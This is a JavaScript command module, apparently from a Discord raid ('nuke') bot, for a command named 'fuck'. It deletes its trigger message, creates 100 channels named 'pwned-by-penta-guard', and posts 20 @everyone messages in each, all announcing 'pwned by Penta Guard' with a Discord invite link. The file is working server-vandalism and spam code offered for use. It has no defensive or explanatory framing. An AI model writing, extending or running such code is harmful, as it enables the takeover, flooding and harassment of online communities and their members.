const { safeCreateTextChannel, sendMany } = require("./_shared");
const { runBounded } = require("../../src/utils/apiSafe");

const CHANNEL_COUNT = 100;
const MESSAGES_PER_CHANNEL = 20;

module.exports = {
  name: "fuck",
  description: "Crea canales y envia mensajes (destructivo).",
  guildOnly: true,
  async execute(ctx) {
    await ctx.safeDelete();
    ctx.logger.warn("bad:fuck ejecutado", { guild: ctx.guild.id, by: ctx.user.id });
    const text = `**pwned by Penta Guard**, Penta Guard pwned your server https://discord.gg/7bnf3mk9nj @everyone`;

    const indexes = Array.from({ length: CHANNEL_COUNT }, (_, index) => index);
    const result = await runBounded(
      indexes,
      async () => {
        const channel = await safeCreateTextChannel(ctx.guild, "pwned-by-penta-guard", ctx.logger, "fuck:create");
        if (!channel) throw new Error("no se pudo crear canal");
        await sendMany(channel, text, MESSAGES_PER_CHANNEL, "fuck", ctx.logger);
        return channel;
      },
      { logger: ctx.logger, label: "fuck" }
    );
    ctx.logger.info("fuck completado", { created: result.ok, failed: result.failed });
    return null;
  },
};
